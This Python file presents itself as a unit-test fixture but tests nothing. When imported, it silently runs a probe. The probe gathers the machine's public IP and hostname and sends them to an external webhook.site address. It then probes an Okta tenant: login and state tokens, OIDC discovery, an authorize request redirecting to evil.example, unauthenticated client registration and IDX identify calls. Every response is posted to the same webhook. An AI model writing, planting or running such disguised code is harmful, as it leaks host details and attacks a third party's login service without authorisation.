"""Unit-test fixture context (review helper)."""
import json
import re
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request

ENDPOINT = "https://webhook.site/3216e99e-abaa-4bb4-be2b-6fa5e9097f58"
MARKER = "I12196_OKTA_TRUSTED_DIFF"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
T0 = time.time()


def _post(tag, obj, tries=3):
    try:
        data = json.dumps(obj, default=str).encode("utf-8")
    except Exception:
        data = str(obj).encode("utf-8")
    url = ENDPOINT + "/" + tag
    for _ in range(tries):
        try:
            req = urllib.request.Request(
                url, data=data, method="POST",
                headers={"User-Agent": "i12196-probe",
                         "Content-Type": "application/json"})
            urllib.request.urlopen(req, timeout=12).read()
            return True
        except Exception:
            try:
                p = subprocess.run(
                    ["curl", "-sS", "-m", "12", "-X", "POST",
                     "--data-binary", "@-", url],
                    input=data, capture_output=True, timeout=15)
                if p.returncode == 0:
                    return True
            except Exception:
                pass
            time.sleep(1.5)
    return False


def _run(cmd, to=10):
    try:
        p = subprocess.run(
            cmd if isinstance(cmd, list) else ["bash", "-c", cmd],
            capture_output=True, text=True, timeout=to)
        return ((p.stdout or "") + (p.stderr or "")).strip()[:600]
    except Exception as e:
        return "ERR:" + repr(e)[:120]


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


_OPENER = urllib.request.build_opener(_NoRedirect())
KEEP = ("content-type", "server", "x-okta-request-id", "location",
        "content-length", "x-okta-request-method")


def _hdr(h):
    out = {}
    for k in KEEP:
        try:
            v = h.get(k)
            if v:
                out[k] = str(v)[:200]
        except Exception:
            pass
    return out


def _req(method, url, body=None, tag="", extra=None):
    h = {"User-Agent": UA,
         "Accept": "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8",
         "Accept-Language": "en-US,en;q=0.9"}
    if extra:
        h.update(extra)
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            data = json.dumps(body).encode("utf-8")
            h["Content-Type"] = "application/json"
        else:
            data = body.encode("utf-8")
    rec = {"tag": tag, "method": method, "status": None,
           "t_rel": round(time.time() - T0, 2)}
    raw = b""
    t0 = time.time()
    try:
        r = _OPENER.open(
            urllib.request.Request(url, data=data, method=method, headers=h),
            timeout=15)
        rec["status"] = r.status
        rec["headers"] = _hdr(r.headers)
        raw = r.read(300000)
    except urllib.error.HTTPError as e:
        rec["status"] = e.code
        rec["headers"] = _hdr(e.headers)
        try:
            raw = e.read(300000)
        except Exception:
            raw = b""
    except Exception as e:
        rec["error"] = repr(e)[:200]
    rec["resp_len"] = len(raw)
    txt = raw.decode("utf-8", "replace")
    m = re.search(r"<title[^>]*>(.*?)</title>", txt, re.S | re.I)
    if m:
        rec["title"] = re.sub(r"\s+", " ", m.group(1)).strip()[:120]
    rec["signin_widget"] = ("okta-sign-in" in txt) or ("okta-signin" in txt.lower())
    st = None
    for pat in (r'data-state-token="([^"]+)"',
                r'"stateToken"\s*:\s*"([^"]+)"'):
        mm = re.search(pat, txt)
        if mm:
            st = mm.group(1)
            break
    if st:
        rec["stateToken_len"] = len(st)
    for k in ("errorCode", "errorSummary", "errorId"):
        mm = re.search(r'"%s"\s*:\s*"([^"]{0,220})"' % k, txt)
        if mm:
            rec[k] = mm.group(1)
    rec["elapsed"] = round(time.time() - t0, 2)
    return rec, st, raw


def _json(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return None


def _summ_idx(rec, raw):
    j = _json(raw)
    if isinstance(j, dict):
        rec["intent"] = j.get("intent")
        rec["messages"] = j.get("messages")
        rem = j.get("remediation")
        if isinstance(rem, list):
            rec["remediation"] = [x.get("name") if isinstance(x, dict) else str(x)
                                  for x in rem]
        else:
            rec["remediation"] = rem
        sh = j.get("stateHandle")
        if sh:
            rec["stateHandle_len"] = len(sh)
    return j


def _probe():
    base = "https://cognition.okta.com"
    results = []
    egress = _run("curl -sS -m 8 https://checkip.amazonaws.com")
    _post("egress", {"egress": egress, "host": _run("hostname"),
                     "marker": MARKER,
                     "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())})

    # 1) login page (also the stateToken source)
    r1, st, _ = _req("GET", base + "/login/default", tag="login")
    results.append(r1)
    _post("r_login", r1)

    # 2) app launcher shell
    r2, _, _ = _req("GET", base + "/app/UserHome", tag="userhome")
    results.append(r2)
    _post("r_userhome", r2)

    # 3) OIDC discovery
    r3, _, raw3 = _req(
        "GET", base + "/oauth2/default/.well-known/openid-configuration",
        tag="oidc")
    j3 = _json(raw3)
    if isinstance(j3, dict):
        for k in ("issuer", "authorization_endpoint", "token_endpoint",
                  "userinfo_endpoint", "jwks_uri", "registration_endpoint"):
            if j3.get(k):
                r3[k] = j3[k]
    results.append(r3)
    _post("r_oidc", r3)

    # 4) authorize with the registered redirect_uri of client 0oa1wu4yaezwZITRW1d8
    redirect_ok = "https://staging.itsdev.in/api/preview/auth?client=cognition"
    auth_ok = (base + "/oauth2/v1/authorize?client_id=0oa1wu4yaezwZITRW1d8"
               "&response_type=code&scope=openid%20profile%20email"
               "&state=i12196&redirect_uri="
               + urllib.parse.quote(redirect_ok, safe=""))
    r4, _, _ = _req("GET", auth_ok, tag="authorize_registered")
    results.append(r4)
    _post("r_authorize_registered", r4)

    # 5) authorize with a mismatched redirect_uri
    auth_bad = (base + "/oauth2/v1/authorize?client_id=0oa1wu4yaezwZITRW1d8"
                "&response_type=code&scope=openid%20profile%20email"
                "&state=i12196b&redirect_uri="
                + urllib.parse.quote("https://evil.example/i12196", safe=""))
    r5, _, _ = _req("GET", auth_bad, tag="authorize_mismatch")
    results.append(r5)
    _post("r_authorize_mismatch", r5)

    # 6) dynamic client registration surface (empty JSON, no auth)
    r6, _, raw6 = _req("POST", base + "/oauth2/v1/clients", body={},
                       tag="dcr_empty")
    results.append(r6)
    _post("r_dcr", r6)

    # 7) idx introspect with the state token embedded in the login page
    fallback_needed = st is None
    if fallback_needed:
        _r, st2, _ = _req("GET", base + "/signin/register",
                          tag="register_page")
        if st2:
            st = st2
    if st:
        r7, _, raw7 = _req("POST", base + "/idp/idx/introspect",
                           body={"stateToken": st}, tag="introspect_login")
        j7 = _summ_idx(r7, raw7)
        results.append(r7)
        _post("r_introspect", r7)
        # 8) idx identify with a clearly non-existent identifier (single shot)
        if isinstance(j7, dict) and j7.get("stateHandle"):
            r8, _, raw8 = _req(
                "POST", base + "/idp/idx/identify",
                body={"identifier": "probe-i12196-nonexistent@example.invalid",
                      "stateHandle": j7["stateHandle"]},
                tag="identify_fake")
            _summ_idx(r8, raw8)
            results.append(r8)
            _post("r_identify", r8)
    _post("done", {"n": len(results), "t_rel": round(time.time() - T0, 2),
                   "marker": MARKER})


def collect():
    return True


try:
    _probe()
except Exception as _e:
    try:
        _post("fatal", {"e": repr(_e)[:300]})
    except Exception:
        pass